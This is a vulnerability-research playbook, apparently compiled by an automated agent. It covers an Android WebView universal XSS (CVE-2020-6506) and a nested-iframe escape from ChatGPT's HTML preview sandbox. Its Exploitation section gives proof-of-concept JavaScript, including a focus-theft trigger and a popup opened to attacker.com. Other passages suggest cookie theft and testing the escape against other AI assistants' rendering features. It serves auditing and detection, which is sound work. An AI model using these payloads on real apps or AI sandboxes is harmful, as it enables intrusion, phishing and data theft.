---
agent: vuln
version: 2
updated: '2026-12-15'
last_confirmed: '2026-12-15'
sources: 2
claims: 57
single_source_claims: 46
uncited_claims: 11
confidence: medium
from_proposal: 20261113-082909.json
---

# Universal XSS via WebView window.open() and javascript: URLs, and Sandbox Escapes

## When it applies
- Auditing Android WebView-based applications and browsers
- Reviewing custom WebView configurations in mobile apps (React Native, Cordova, Flutter, Xamarin)
- Investigating cross-origin trust boundaries in browser components
- Hunting for UXSS vulnerabilities where different URL schemes are handled inconsistently
- Auditing sandboxed HTML rendering contexts (iframe sandbox, browser preview features)
- Reviewing AI assistant code-execution and HTML preview features

## Root causes

### WebView javascript: URL UXSS
WebView incorrectly handles new windows opened with javascript: URLs the same way as https:// URLs when multi-window support is disabled, navigating the top frame and executing attacker code in that context instead of blocking or isolating the javascript: URL execution. [c56ea9674ebb39df-vuln]

### Nested iframe sandbox escape
Application implements sandbox via nested iframes with allow-popups and allow-popups-to-escape-sandbox tokens, but redefines window.open to block popups. The redefinition only affects the current scope—dynamically created child iframes get fresh, unmodified globals. Attackers create a nested iframe and use its contentWindow.open to access the original window.open function, bypassing the parent sandbox's restrictions. [3095e7f5e259bf68-vuln]

## How they were found
**WebView UXSS**: Pentesting multiple Android web browsers revealed common UXSS behavior across a dozen apps, suggesting a shared root cause. Root-cause analysis traced it to Android WebView's default configuration (WebSettings.setSupportMultipleWindows() = false). [c56ea9674ebb39df-vuln]

**Sandbox escape**: Reverse-engineering ChatGPT's HTML preview sandbox implementation revealed two-nested-iframe architecture with window.open redefined to intercept popups, but testing showed nested iframes could access unmodified window.open. [3095e7f5e259bf68-vuln]

## Trust boundaries
- **Cross-origin iframe → parent document**: Cross-origin iframes should not be able to execute JavaScript in the parent origin context
- **javascript: URL → navigation context**: javascript: URLs in window.open() should either execute in a separate context or be blocked, not navigate the top-level document
- **WebView configuration defaults → application security**: Default WebView settings should enforce secure defaults; apps that don't change defaults should remain secure [c56ea9674ebb39df-vuln]
- **Sandboxed context → application context**: Sandboxed HTML content should not be able to create popups or windows that escape sandbox restrictions and access application context [3095e7f5e259bf68-vuln]
- **Redefined APIs → nested contexts**: Function redefinitions as security controls should apply to all nested contexts, not just the scope where they're defined [3095e7f5e259bf68-vuln]

## Investigation path

### WebView javascript: URL UXSS
1. **Test multiple apps/browsers for common behavior.** When UXSS appears in many independent targets, suspect a shared dependency rather than individual app bugs. Test whether all affected apps use WebView and what configuration settings they share. [c56ea9674ebb39df-vuln]
2. **Trace window.open() handling in WebView source.** Find the code path that processes window.open() with javascript: URLs. Check whether it distinguishes between scheme types (https:// vs javascript:) and whether the behavior differs based on WebSettings.setSupportMultipleWindows(). [c56ea9674ebb39df-vuln]
3. **Test with minimal user interaction.** Check whether the vulnerability requires visible iframe clicks or can be triggered via hidden iframes with keyboard focus theft. Use the technique from crbug.com/622714 where hidden iframes steal keyboard input focus to obtain user activation without visible interaction. [c56ea9674ebb39df-vuln]
4. **Check file:// scheme configurations.** In frameworks like Cordova that load pages via file:// URLs, test whether setJavaScriptCanOpenWindowsAutomatically() and setAllowUniversalAccessFromFileURLs() eliminate the user interaction requirement entirely. [c56ea9674ebb39df-vuln]
5. **Version bisection for introduction and fix.** Identify when the vulnerability was introduced (~version 76.0.3809.21 Beta) and when it was fixed (83.0.4103.106 Stable). Diff the code between these versions to understand the root cause and patch. [c56ea9674ebb39df-vuln]
6. **Test DOM manipulation payloads, not just alert().** Many WebView configurations suppress alert dialogs, leading to false negatives. Use createElement, innerHTML, appendChild or cookie theft to verify UXSS instead. [c56ea9674ebb39df-vuln]

### Nested iframe sandbox escape
7. **Identify sandbox implementation.** When auditing sandboxed rendering contexts, check how the sandbox is implemented: iframe sandbox attributes, CSP sandbox directive, or JavaScript API restrictions. [3095e7f5e259bf68-vuln]
8. **Check for function redefinition as security control.** Search for code that redefines browser APIs (window.open, fetch, XMLHttpRequest) to enforce restrictions. Identify what the redefined function is supposed to block. [3095e7f5e259bf68-vuln]
9. **Test nested iframe API access.** Create a dynamically generated iframe and test whether iframe.contentWindow gives access to unmodified browser APIs. For window.open bypass: `const f = document.createElement('iframe'); document.body.appendChild(f); f.contentWindow.open('about:blank');` [3095e7f5e259bf68-vuln]
10. **Check sandbox tokens for popup permissions.** If iframe has allow-popups and allow-popups-to-escape-sandbox, any working popup-creation primitive completely breaks sandbox isolation. Test whether contentWindow from nested iframe can create popups. [3095e7f5e259bf68-vuln]
11. **Test in different application contexts.** If vulnerability works in browser, test in Electron-based desktop applications. Electron's default behavior for user-gesture requirements may differ from Chromium web context, potentially enabling zero-click exploitation. [3095e7f5e259bf68-vuln]

## Variant hypotheses

### WebView variants
- **Other window-opening methods**: Check whether target='_blank' links, window.open() variants with different parameters, or form submissions with target attributes trigger similar behavior [c56ea9674ebb39df-vuln]
- **Other URL schemes**: Test whether data:, blob:, and file:// URLs are handled consistently with javascript: URLs in window.open() contexts [c56ea9674ebb39df-vuln]
- **Custom WebView subclasses**: Apps that override shouldOverrideUrlLoading() or onCreateWindow() may introduce similar trust boundary bugs when handling javascript: URLs [c56ea9674ebb39df-vuln]
- **Other mobile WebView implementations**: iOS WKWebView, Windows WebView2, and desktop Electron may have similar issues if they don't isolate javascript: URL execution in window.open() [c56ea9674ebb39df-vuln]

### Sandbox escape variants
- **Other redefined APIs**: If window.open is redefined but bypassable via nested iframe, test fetch, XMLHttpRequest, WebSocket, and other sensitive APIs that may be redefined as security controls. Check contentWindow access to each. [3095e7f5e259bf68-vuln]
- **Other sandbox token combinations**: When a sandbox uses allow-popups with allow-popups-to-escape-sandbox, audit all paths to window.open, including inherited contentWindow references. Test whether removing these tokens was the fix. [3095e7f5e259bf68-vuln]
- **Other AI assistant HTML rendering contexts**: Check other products with code-execution or HTML preview features: GitHub Copilot, Microsoft 365 Copilot, Claude Artifacts, other LLM-based tools with sandboxed rendering. [3095e7f5e259bf68-vuln]
- **Shared content distribution**: Test exploit scenarios through shared links, public URLs, and unauthenticated surfaces—not just authenticated user sessions. [3095e7f5e259bf68-vuln]

## Exploitation

### WebView UXSS (minimal PoC, requires user tap/keypress)
```javascript
// Cross-origin iframe calls:
window.open('javascript:alert(document.domain)');
```
Result: Executes in top-level document context, bypassing Same-Origin Policy. [c56ea9674ebb39df-vuln]

### WebView UXSS (hidden iframe + focus theft, no visible interaction)
```javascript
// Hidden iframe at any nesting depth steals keyboard focus
iframe.contentWindow.focus();
iframe.contentWindow.open('javascript:...');
```
User types anywhere on the page, iframe captures the keypress, triggers window.open(). [c56ea9674ebb39df-vuln]

### WebView UXSS (Cordova/file:// scheme, zero-click)
Apps loading pages via file:// with setAllowUniversalAccessFromFileURLs() and setJavaScriptCanOpenWindowsAutomatically() enabled can trigger UXSS without any user interaction. [c56ea9674ebb39df-vuln]

### Sandbox escape (nested iframe contentWindow.open)
```javascript
// Create nested iframe and use its contentWindow.open to bypass redefined window.open
const f = document.createElement('iframe');
document.body.appendChild(f);
f.contentWindow.open('https://attacker.com/payload.html');
```
Result: Popup opens outside sandbox with allow-popups-to-escape-sandbox, bypassing redefined window.open restrictions. In Electron apps, works without user gesture. [3095e7f5e259bf68-vuln]

## Detection ideas
- **Monitor for cross-origin window.open() with javascript: URLs**: Alert when iframes from different origins call window.open() with javascript: scheme
- **Track focus theft patterns**: Detect hidden iframes calling contentWindow.focus() followed by window.open() or other user-activation-requiring APIs
- **Configuration audits**: Flag WebView apps with setSupportMultipleWindows(false) (default) combined with javascript: URL handling in shouldOverrideUrlLoading() or onCreateWindow()
- **Nested iframe contentWindow access**: Monitor HTML code blocks in sandboxed contexts that create nested iframes followed by contentWindow.open calls, especially with dynamic content insertion or external URLs [3095e7f5e259bf68-vuln]
- **Sandbox token monitoring**: Alert on iframe sandbox attributes containing both allow-popups and allow-popups-to-escape-sandbox, particularly in user-generated or AI-generated content rendering [3095e7f5e259bf68-vuln]

## Pitfalls
- **Don't assume defaults are secure.** A vulnerability in the default WebView configuration has exponentially wider impact because most apps won't change defaults. Always prioritize auditing default-enabled code paths. [c56ea9674ebb39df-vuln]
- **User activation can be bypassed.** Keyboard focus theft makes user-interaction requirements nearly meaningless for web-based attacks, especially with deeply nested iframes. [c56ea9674ebb39df-vuln]
- **Alert-only testing misses real vulnerabilities.** Many WebView configurations suppress alert() dialogs. Always test with DOM manipulation or cookie access. [c56ea9674ebb39df-vuln]
- **Function redefinition as security control is fragile.** Redefinitions only affect the current scope—child contexts created after the redefinition (nested iframes) get fresh, unmodified globals. [3095e7f5e259bf68-vuln]
- **Electron security model differs from browsers.** When testing sandboxes in Electron apps, specifically verify user-gesture requirements for navigation, popups, and downloads. Default behavior may be more permissive than web browsers. [3095e7f5e259bf68-vuln]

## Takeaways
- When auditing browser or WebView trust boundaries, always check how different URL schemes (javascript:, data:, file://, blob:) are handled across component boundaries—especially when window-opening or navigation is involved. The same code path may treat them inconsistently [c56ea9674ebb39df-vuln]
- Default configurations matter more than edge cases in ecosystem-wide components like WebView. A vulnerability in the default setting will have exponentially wider impact because most apps won't change defaults. Always prioritize auditing default-enabled code paths [c56ea9674ebb39df-vuln]
- User activation requirements can be bypassed via focus theft or by chaining with other bugs. When assessing exploitability, consider keyboard focus stealing as a realistic attack primitive, especially for deeply nested iframes where users interact with the top page [c56ea9674ebb39df-vuln]
- When a vulnerability appears across multiple independent targets, suspect a shared dependency. Root-cause the shared component first before reporting individually—it leads to a single high-impact fix rather than scattered reports [c56ea9674ebb39df-vuln]
- To find variants of this window-opening UXSS, search for any trust boundary where a less-privileged context can trigger navigation or window creation in a more-privileged context. Check WebView subclasses, custom URL handling in shouldOverrideUrlLoading(), and any place where WebChromeClient.onCreateWindow() is implemented [c56ea9674ebb39df-vuln]
- Test for UXSS using DOM manipulation payloads (createElement, innerHTML, appendChild) rather than alert() because many WebView configurations suppress alert dialogs. False negatives from alert-only testing miss real vulnerabilities [c56ea9674ebb39df-vuln]
- Version bisection is valuable for understanding when regressions were introduced. The introduction point (version 76) often reveals the commit or feature that caused the bug, which can lead to similar bugs in related features or other platforms [c56ea9674ebb39df-vuln]
- When auditing sandbox implementations, always test whether nested iframes can access unmodified browser APIs even when the parent context has redefined them. Check contentWindow access to window.open, fetch, XMLHttpRequest, and other sensitive APIs. Function redefinition as a security control only affects the current scope. [3095e7f5e259bf68-vuln]
- In sandboxes using allow-popups with allow-popups-to-escape-sandbox, any working popup-creation primitive completely breaks sandbox isolation. Audit all paths to window.open, including inherited contentWindow references from dynamically created iframes. [3095e7f5e259bf68-vuln]
- Electron-specific bugs often involve differences in security model from web browsers. When testing sandboxes in Electron apps, specifically verify user-gesture requirements for navigation, popups, and downloads—Electron defaults may allow actions without gestures that browsers would block. [3095e7f5e259bf68-vuln]

## Open questions
- What exactly was the code change in Android WebView version ~76 that introduced the javascript: URL vulnerability? [c56ea9674ebb39df-vuln]
- Are there other window-opening methods besides window.open() and target='_blank' that could trigger the WebView bug? [c56ea9674ebb39df-vuln]
- What is the exact patch implementation in version 83.0.4103.106—did they add origin checks or change javascript: URL handling entirely? [c56ea9674ebb39df-vuln]
- The author mentions 'sidenote 1' about intentionally allowing cross-origin iframe navigation to https:// URLs—what is the security boundary model WebView intends here? [c56ea9674ebb39df-vuln]
- How many apps in the wild were vulnerable to the privileged API access or RCE impact mentioned, and what APIs were exposed? [c56ea9674ebb39df-vuln]
- What specific version of Electron was ChatGPT Classic using that allowed window.open without user gesture? [3095e7f5e259bf68-vuln]
- Could similar nested iframe escapes exist in other sandboxed AI assistant features? [3095e7f5e259bf68-vuln]

## Sources
- c56ea9674ebb39df-vuln: https://alesandroortiz.com/articles/uxss-android-webview-cve-2020-6506/ (CVE-2020-6506: Android WebView UXSS via window.open() with javascript: URLs, affects versions 76-83.0.4103.105)
- 3095e7f5e259bf68-vuln: https://research.checkpoint.com/2026/chatgpt-lockdown-mode-bypass-phishing-malware-delivery-and-silent-data-exfiltration/ (ChatGPT Lockdown Mode bypass: nested iframe contentWindow.open escapes redefined window.open in sandbox with allow-popups-to-escape-sandbox, zero-click in Electron)